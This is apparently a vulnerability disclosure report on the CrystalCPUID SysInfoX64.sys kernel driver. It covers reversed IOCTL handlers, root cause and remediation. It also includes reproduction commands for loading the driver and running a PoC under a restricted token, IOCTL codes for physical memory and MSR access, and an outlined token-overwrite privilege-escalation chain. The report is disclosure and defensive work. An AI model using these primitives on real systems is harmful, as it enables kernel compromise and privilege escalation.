  │  CreateFileW(L"\\\\.\\CrystalSysInfo", GENERIC_READ|GENERIC_WRITE)
  │    → device created by a bare IoCreateDevice without a security descriptor
  ▼
DeviceIoControl(h, 0x9C406480, {0x100000, 4, 8}, 12, out, 32, ...)
  │
IRP_MJ_DEVICE_CONTROL → sub_11F50
  │  compares Parameters.Read.ByteOffset.LowPart == IoControlCode; no caller validation
  ▼
sub_111B0(SystemBuffer, 12, SystemBuffer, 32, &Information)
  │  n = in[1] * in[2] = 32
  │  MmMapIoSpace(0x100000, 32, MmNonCached)
  │  copies dwords (width=4) into SystemBuffer
  ▼
The I/O manager copies SystemBuffer back to the user buffer
  │
  ▼
User mode receives 32 bytes starting at physical address 0x100000
```

## 2. Entry point and device object

`DriverEntry` (`0x16010`) only initializes the security cookie (`qword_14188` / `qword_14180`, XORed with `MEMORY[0xFFFFF78000000320]`) and then calls `sub_12240`. `sub_12240` points `MajorFunction[0]`, `[2]` and `[14]` at the same `sub_11F50`, registers `DriverUnload = sub_11EA0`, then creates the device with `IoCreateDevice` (extension `0x390` bytes, device type `0x9C40`, `Characteristics = 0`, `Exclusive = 0`, no security descriptor), zeroes the extension, creates the `\DosDevices\CrystalSysInfo` symbolic link, sets the open counter `dword_14190` to 0 and finally calls `KeInitializeDpc`.

The device extension contains 16 interrupt slots (56 bytes each) and the interrupt service routine table `off_14100`, which back the `IoConnectInterrupt` function of `0x9C40A580`.

## 3. IRP dispatch

`sub_11F50` is the only IRP handler:

- `IRP_MJ_CREATE` (0) and `IRP_MJ_CLOSE` (2) only increment/decrement `dword_14190`; no access check is attached;
- Any other IRP except `IRP_MJ_DEVICE_CONTROL` (14) returns `0xC0000002` (`STATUS_NOT_IMPLEMENTED`);
- For IOCTLs, it reads `CurrentStackLocation->Parameters.Read.ByteOffset.LowPart` (stack offset +0x18, shared with `Parameters.DeviceIoControl.IoControlCode`) as the `IoControlCode` and compares it against constants to enter the handler. `InputBufferLength` (`Parameters.Create.Options`, +0x10) and `OutputBufferLength` (`Parameters.Read.Length`, +0x8) are passed through unchanged and validated (or not) by each handler.

## 4. Implementation of the dangerous primitives

- `sub_11010` (RDMSR): `*out = __readmsr(*in)`. No allowlist, no length validation; `*info = 8` is unrelated to the real output length.
- `sub_11050` (WRMSR): `__writemsr(*in, in[1] + ((unsigned __int64)in[2] << 32))`; the index and the 64-bit value are fully user-controlled.
- `sub_111B0` (physical read): requires `InputBufferLength == 12`, calls `MmMapIoSpace(..., in[1]*in[2], MmNonCached)` with `in[0]` (32-bit, zero-extended) as the physical address, and copies element by element (width 1/2/4) into `SystemBuffer`; `*info` is set to the output buffer length.
- `sub_112B0` (physical write): requires `InputBufferLength >= 12 + in[1]*in[2]`; the data to write starts at input offset +12 and is written element by element after `MmMapIoSpace`.
- `sub_113C0` (physical copy): 16-byte input; after two `MmMapIoSpace` calls, copies the source physical range element by element to the destination physical range.
- `sub_11540` (physical fill): 16-byte input; repeats `in[1]` according to the width into the physical address mapped from `in[0]`.
- `sub_110A0` / `sub_11130` (port read/write): the port number comes from `in[0]`; byte/word/dword `in` or `out` is selected by the IOCTL; no port allowlist.
- `sub_11D40` / `sub_11E10` (PCI configuration read/write): bus number, device/function, offset and data all come from user input and are handed to the HAL's `HalGetBusDataByOffset` / `HalSetBusDataByOffset`.
- `sub_11650` (`0x9C40A580`): addresses the device extension with `56 * index` without bounds checking and reads `off_14100[index]` as the interrupt service routine passed to `IoConnectInterrupt`.

## 5. Why a standard user can exploit it

1. **The device can be opened**: it is created by `IoCreateDevice`, the driver does not use `IoCreateDeviceSecure`, and access control relies entirely on the default DACL. Whether the default DACL allows a standard user to open `\\.\CrystalSysInfo` with read/write access must be confirmed in a VM with WinObj / `accesschk`; there is no second check at the code level.
2. **No identity check**: none of the 17 imported functions is a security API such as `SeAccessCheck`, `SeTokenIsAdmin`, `SeCaptureSubjectContext`, `ExGetPreviousMode` or `IoValidateDeviceIoControlAccess`.
3. **Kernel primitives are driven directly by user input**: MSR index, physical address, port number, PCI address, and the data and lengths for copy/fill all come from `SystemBuffer`; the driver applies no allowlist and no range restriction.
4. **Incomplete length and return-value handling**: the MSR path ignores buffer lengths entirely, the physical memory path computes lengths with 32-bit multiplication, and `MmMapIoSpace` return values are not checked. These defects let a normal user reliably trigger a bugcheck even without completing privilege escalation.

Dynamic status: on the analysis host, `sc start` returns `0x800B010C` and the driver cannot be loaded (the block source — certificate revocation check or the vulnerable driver blocklist — was not further distinguished; HVCI and the blocklist are both enabled on that host). The conclusions in this report come from static reversing in IDA (database `SysInfoX64.sys.i64`, ImageBase `0x10000`). The driver has since been loaded in an isolated test VM and `CreateFileW(\\\\.\\CrystalSysInfo)` succeeded there; the remaining restricted-token checks are listed in the reproduction section below.

## 6. Root cause

1. `\Device\CrystalSysInfo` is created by a bare `IoCreateDevice` (no security descriptor, no `IoCreateDeviceSecure`), so access control depends entirely on the default DACL;
2. The dispatch routine `sub_11F50` and the individual handlers do not validate the caller's identity and do not call `IoValidateDeviceIoControlAccess` to enforce the IOCTL Access bits;
3. The driver exposes arbitrary MSR, arbitrary physical memory, arbitrary port and arbitrary PCI configuration space access as generic IOCTLs instead of narrowing them to fixed-address, fixed-length, purpose-specific interfaces;
4. Missing length validation (MSR path), 32-bit multiplication overflow (physical memory path), unchecked `MmMapIoSpace` return values and an unbounded interrupt slot index add memory-corruption and denial-of-service surfaces.

## 7. Remediation

1. Stop distributing the driver. CrystalCPUID is discontinued and `SysInfoX64.sys` is a 2005 component; current CrystalDiskInfo / CrystalDiskMark no longer ship any kernel driver, and the old archive packages should be withdrawn or replaced.
2. If hardware access must be kept: create the device with `IoCreateDeviceSecure` and an SDDL that allows only SYSTEM and Administrators (for example `D:P(A;;GA;;;SY)(A;;GA;;;BA)`), and validate the caller in the dispatch routine (`IoValidateDeviceIoControlAccess` / verify the calling process image signature).
3. Remove the generic physical memory mapping, MSR read/write, port read/write and PCI configuration read/write interfaces; replace the required functionality with fixed-address, fixed-length, allowlisted operations.
4. Perform all length calculations in 64-bit arithmetic with overflow checks; check `MmMapIoSpace` return values; add a NULL check and buffer length validation to the `0x9C402664` branch; bound the interrupt slot index to `< 16` in `sub_11650`.
5. Long term: information that user mode can obtain through WMI / SetupAPI / inbox drivers should not be collected with a custom kernel driver.

# Affected Versions and Distribution Verification

(This is a local kernel driver vulnerability with no remote assets; this section documents the verification of the affected package and proves that the vendor's official archive still distributes the same driver.)

Analyzed sample:

| Item | Value |
|------|-------|
| Product | CrystalCPUID 4.15.5.0 (Crystal Dew World / hiyohiyo) |
| Driver file | `SysInfoX64.sys` (package root, together with `SysInfoX64.dll`) |
| File size | 18,128 bytes (x64) |
| SHA-256 | `7049f3c939efe76a5556c2a2c04386db51daf61d56b679f4868bb0983c996ebb` |
| SHA-1 | `f0c463d29a5914b01e4607889094f1b7d95e7aaf` |
| MD5 | `5228b7a738dc90a06ae4f4a7412cb1e9` |
| Authentihash SHA-256 | `a82d08ef67bdfccf0a2cf6d507c9fbb6ac42bd74bf2ade46ec07fe253deb6573` |
| PE timestamp | 2005-09-18 21:24:12 UTC (2005-09-19 05:24:12 on a GMT+8 host) |
| Debug path | `d:\hotproject\sysinfo\sys\lib\amd64\SysInfo.pdb` |
| Digital signature | `Get-AuthenticodeSignature` returns Valid; signer `E=hiyohiyo@crystalmark.info, CN=Noriyuki MIYAZAKI, C=JP`, certificate valid until 2008-09-24 (timestamped) |
| Device object | `\Device\CrystalSysInfo`, symbolic link `\DosDevices\CrystalSysInfo`, device type `0x9C40` |
| Service loading | `CrystalCPUIDx64.exe` (requireAdministrator) → `LoadLibraryA("SysInfoX64.dll")` → `CreateSysInfo`; the DLL imports `CreateServiceA` / `StartServiceA` / `OpenServiceA` / `ControlService` / `DeleteService` and contains `SysInfoX64.sys`, `CrystalSysInfo`, `\\.\CrystalSysInfo` |
| Analysis database | IDA database `SysInfoX64.sys.i64`; ImageBase 0x10000; `sub_xxxxx` in this report is the IDA function name/address, e.g. `sub_111B0` is at `0x111B0` |

Packages re-downloaded from the vendor site and verified on 2026-12-20:

| Package | Size | Driver inside | Conclusion |
|---------|------|---------------|------------|
| `CrystalCPUID415x64.zip` | 419,382 B | `SysInfoX64.sys`, 18,128 B | **Byte-for-byte identical to the analyzed sample (same SHA-256); this is the sample's origin** |
| `CrystalDiskInfo9_9_5.zip` (2026-11-15, current) | 8,550,138 B | no .sys | Current release no longer ships a driver |
| `CrystalDiskInfo8_9_0a.zip` (last archived release) | 6,708,875 B | no .sys | Does not ship a driver |
| `CrystalDiskMark9_0_3.zip` (2026-05-24, current) | 3,725,706 B | no .sys | Does not ship a driver |

Conclusion: the driver belongs to Crystal Dew World's early hardware-information component and is distributed with CrystalCPUID 4.15.5.0 (a product line discontinued in 2007); **the vendor's official archive still offers a package that contains the vulnerable driver**. Disclosure should therefore describe it as a legacy component / old archive package, not as a 0-day in current CrystalDiskInfo or CrystalDiskMark.

Public references as of 2026-12-20: LOLDrivers lists this driver (id `84ccb68d-ce34-4aa2-98d5-7f473c2e1b07`, category "vulnerable driver", MITRE ATT&CK T1068, Verified = TRUE, added 2023-01-09; its sample SHA-256 matches this report); the `namazso/physmem_drivers` collection includes the same `SysInfo.sys`. No CVE has been assigned to this driver.

# Reproduction Steps and Evidence

Environment and prerequisites: an isolated test VM (Windows 7 / Windows 10 x64 recommended; HVCI and the Microsoft vulnerable driver blocklist disabled; take a snapshot); one administrator account and one standard user account.

0. Prepare the driver (inside the VM)

Copy the same-hash `SysInfoX64.sys` to `C:\test\SysInfoX64.sys`. Alternatively, run CrystalCPUID and let `SysInfoX64.dll` register the service itself; the effect is the same.

1. Register and load the driver (administrator)

```
sc create SysInfoX64 type= kernel start= demand binPath= C:\test\SysInfoX64.sys
sc start SysInfoX64
sc query SysInfoX64
```

Expected: `STATE : 4 RUNNING`. If error 1073 (service already exists) is returned, the product has already registered a service; skip `sc create`.

2. Confirm that the device can be opened (no extra tools required)

`\\.\` is the device namespace, not a file-system path, so `Get-ChildItem` / `icacls` cannot list it; WinObj and accesschk are optional Sysinternals tools and can be skipped without affecting the verification. What matters is whether a restricted token can open and use the device, and the PoC can test that by itself:

```
runas /trustlevel:0x20000 "cmd /c C:\test\sysinfo_poc.exe /probe > C:\test\probe_std.txt 2>&1"
type C:\test\probe_std.txt
```

`runas /trustlevel:0x20000` starts the process with a "basic user" restricted token (the Administrators group is marked DENY-ONLY and all privileges are removed). If the file contains `[+] CreateFileW(\\.\CrystalSysInfo) ok`, the device can be opened with standard-user rights.

(Optional) If Sysinternals is installed, use `accesschk64.exe -o \Device\CrystalSysInfo` or WinObj to view the DACL of `\Device\CrystalSysInfo`; without those tools, run `dev_acl.ps1` from the same directory to print the SDDL:

```
powershell -ExecutionPolicy Bypass -File dev_acl.ps1
```

> [Figure 12: WinObj view of the \Device\CrystalSysInfo device object and DACL (VM).]
>
> ![image-20261220142223107](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220142223107.png)

3. Run the read-only PoC under a restricted token

The recommended approach is to open a restricted-token cmd window so that the commands and output stay in the same window and can be captured:

```
runas /trustlevel:0x20000 "cmd /k cd /d C:\test"
```

In the new window, run:

```
sysinfo_poc.exe /probe
sysinfo_poc.exe /msr 0x10
sysinfo_poc.exe /lstar
sysinfo_poc.exe /phys 0xF0000 32
sysinfo_poc.exe /smbios
sysinfo_poc.exe /port 0x80
sysinfo_poc.exe /pci 0 0 0 0x00 4
```

To keep per-command logs, redirect each command to a file instead:

```
runas /trustlevel:0x20000 "cmd /c C:\test\sysinfo_poc.exe /lstar > C:\test\lstar.txt 2>&1"
type C:\test\lstar.txt
```

Note: the PoC's Chinese console strings may be dropped under some code pages (leaving only ASCII); the complete text is in `sysinfo_poc.log` (UTF-8) next to the executable. Interpret results by the ASCII fields such as `RDMSR(...)`, `PHYS[...]` and `PCI[...]`.

Expected output (format example; actual values come from the VM):

```
=== Crystal SysInfoX64.sys \\.\CrystalSysInfo PoC（只读） ===
[+] CreateFileW(\\.\CrystalSysInfo) ok
[+] 设备打开成功，版本/打开计数 = 1（返回 4 字节）

[+] RDMSR(0x00000010) = 0x0000003A1F2C5D81（8 字节）
[+] RDMSR(0xC0000082) = 0xFFFFF80012345678（8 字节）        <- KiSystemCall64, kernel base
[+] PHYS[0x000F0000..0x000F0020] = 5F 53 4D 5F ...           <- _SM_ signature
[+] _SM_ 签名 @ 物理 0x000F0000: 5F 53 4D 5F ...
[+] in al,  0x0080 = 0xFF
[+] PCI[b=0 d=0 f=0 off=0x00] = 86 80 34 12
done - read only, nothing was written
```

Interpretation:

- `/msr` returns a non-zero, increasing TSC, proving that a normal process can make the kernel execute an arbitrary `rdmsr`;
- `/lstar` returns a canonical kernel address of the form `0xFFFFF8xx...`, proving that KASLR can be bypassed;
- `/phys` and `/smbios` read a real SMBIOS/RSDP signature, proving arbitrary physical memory read;
- `/port` and `/pci` return data, proving arbitrary I/O port and PCI configuration space read.

> [Figure 13: PoC output under a standard-user context (VM).]
>
> ![image-20261220142145801](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets/image-20261220142145801.png)

4. Write-primitive verification (VM snapshot only; do not run on a physical machine)

Verify these separately inside the snapshot; if any step fails or bugchecks, roll back immediately:

- `0x9C40A4C0`: write a known string to `MappedPage`, then read it back with `0x9C406480` to prove the physical memory write;
- `0x9C402608`: write a harmless MSR (for example one that only affects performance counters) to confirm the WRMSR path;
- `0x9C40A540`: read and write a read-only field in PCI configuration space to confirm the PCI write path;
- Privilege-escalation chain: use `0x9C406480` to scan physical memory for the current process's `EPROCESS` (by image name + PID), take the page-table physical address from `EPROCESS.DirectoryTableBase`, walk the page tables to translate `EPROCESS.Token` into a physical address, then overwrite it with the System token using `0x9C40A4C0`. This chain is long; verify it step by step inside the snapshot.

Warning: physical memory write, WRMSR (especially `IA32_LSTAR`), port write and PCI write can all trigger a bugcheck or a hardware exception in a single step. **Do not run them on a physical machine, a production system, or a VM without a snapshot.**

5. Cleanup (administrator)

```
sc stop SysInfoX64
sc delete SysInfoX64
```

If the service was registered by the product, stop it but do not delete it.

**Evidence files** (all bundled in this folder):

- Driver (x64, analyzed sample; SHA-256 `7049f3c939efe76a5556c2a2c04386db51daf61d56b679f4868bb0983c996ebb`): [x64/SysInfoX64.sys](./x64/SysInfoX64.sys)
- PoC source: [PoC/sysinfo_poc.c](./PoC/sysinfo_poc.c)
- Compiled x64 PoC: [PoC/sysinfo_poc.exe](./PoC/sysinfo_poc.exe)
- Device DACL query helper (no Sysinternals required): [PoC/dev_acl.ps1](./PoC/dev_acl.ps1)
- IDA and VM screenshots: [SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets](./SysInfoX64_CrystalSysInfo_Arbitrary_PhysMem_and_MSR_LPE_EN.assets)
- Demonstration video: [SysInfoX64.mp4](./SysInfoX64.mp4)

# References

1. Vendor website: https://crystalmark.info/

2. CrystalCPUID product page: https://crystalmark.info/en/software/crystalcpuid/

3. Download page (source of the sample): https://crystalmark.info/en/download/

4. Archive package containing the driver: https://crystalmark.info/download/archive/CrystalCPUID/CrystalCPUID415x64.zip

5. LOLDrivers entry: https://www.loldrivers.io/drivers/84ccb68d-ce34-4aa2-98d5-7f473c2e1b07/

6. namazso/physmem_drivers: https://github.com/namazso/physmem_drivers
